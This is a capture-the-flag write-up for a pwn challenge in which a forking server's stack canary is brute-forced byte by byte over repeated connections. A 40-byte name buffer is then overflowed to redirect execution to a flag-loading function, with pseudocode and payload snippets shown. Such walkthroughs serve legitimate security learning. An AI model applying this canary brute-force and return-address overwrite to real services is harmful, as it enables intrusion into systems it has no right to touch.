# santa hunter

Unfortunately Santa is hiding from you. Can you find him?

Each connection is handled by a new eager elf to handle your search, complete with a tiny, magical pocket watch—a Stack Canary—to detect any tampering with its stack, and like all good elfs from the north pole their watches are set to the same time

[⬇️ main-old.zip](./main-old.zip)
[⬇️ main-updated.zip](./main-updated.zip)

# Writeup

First a quick overview of the binary; it is a elf with stack canaries enable and address randomization disabled. It is a network server that listens for connections and spawns a new fork to handle each connection. Each connection is asked for their name length, and their name before they need to go through a "santa hunt" by selecting a location to look until they find santa.

Once santa is found the elf will print from a memory the name of the location he was found. That memory address is named `location` and the contents upon start is `sleigh`.

Loading the binary in Ghidra shows that the program runs the function [santa_finder(user_fd)](./assets/santa_finder.c) with the client connection file descriptor as a parameter.

This starts by calling [greet_user(user_fd)](./assets/greet_user.c), which asks for your name length and name, then greets you by name.

![staaack](./assets/stack_canary.png)

The length you give is converted to int and used as a parameter to set the length it expect your name to be. Then it reads that many bytes from the socket into a local buffer of 40 bytes allocated for the name. This allows us to overflow the buffer if we give a length larger than 40 bytes and give more than 40 bytes of name data. 

Doing this crashes the connection due to stack canary violation when going over 40 bytes.

![alt text](./assets/stacksmashing.png)

The reason is that the 41th byte is the first byte of `local_10` which is expected to be `0x00`. Stack canary always starts with a nullbyte.

Looking at the [CTF Handbook](https://ctf101.org/binary-exploitation/stack-canaries/) they explain the value is determinated upon start, and forking will keep the same value. So this is what the hint "their watches are set to the same time" is about. We can connect multiple times to leak the stack canary value byte by byte, then use that value to overwrite the canary when we overflow the buffer. With psudo code that is:

```python
canary = b""
for i in range(8): # 8 bytes canary
    for guess in range(256): # 0x00 to 0xff
        conn = connect_to_server()
        length = 40 + len(canary) + 1 # 40 bytes for name, + canary bytes guessed, + 1 byte to guess
        payload = b"A" * 40 + canary + bytes([guess]) # 40 bytes name + known canary + new guessed byte
        conn.send(length)
        conn.send(payload)
        if (not connection_terminated): # We were not terminated, then we know the byte is correct!
            canary += bytes([guess])
            break
```

So in my [solve.py](./solve.py) script I first leak the stack canary value. Then I needed to craft an exploit to be able to load the flag. Luckily the elf has a [load_flag_to_location](./assets/load_flag_to_location.c) function that reads the flag from disk and loads it into the memory address previsosly containing `sleigh`. So all I need to do is a buffer overflow to overwrite the return address of `greet_user` to jump to [load_flag_to_location](./assets/load_flag_to_location.c). This outputs an `Flag file not found` on the server when flag is not found which was helpful for debugging when running the server locally. Just removed the `flag.txt` and tried to figure out how to use ROP to jump to that function.

The stack layout after overflowing the buffer is like this:

```
|---------------------|
| Return Address      | <--- Overwrite this to jump to load_flag_to_location
|---------------------|
| RBP                 |
|---------------------|
| Stack Canary        | <--- Overwrite this with the correct canary value
|---------------------|
| Name Buffer (40 B)  | <--- Overflow this buffer
|---------------------|
```

So the payload  to the exploit bacame:

```python
payload = b"A" * 40               # Overflow name buffer
payload += canary                  # Overwrite stack canary with correct value
payload += b"B" * 8                # Overwrite RBP (not important)
payload += p64(elf.sym['load_flag_to_location'])  # Overwrite return address to jump to load_flag_to_location
```

Somehow that did not really work. And after checking around it seems like I need to call another function `print_intro` before calling `load_flag_to_location`. Not sure why but adding that made it work. So the final payload became:

```python
payload = b"A" * 40
payload += canary
payload += b"B" * 8  # RBP
payload += p64(elf.sym['print_intro'])  # Not sure why but we need this..
payload += p64(elf.sym['load_flag_to_location'])  # now it gets called *after* the intro
```

Now making [this solve.py script](./solve.py) and running it gave me the flag after it managed to brute the canary.

# Flag

```
flag{goes_here}
```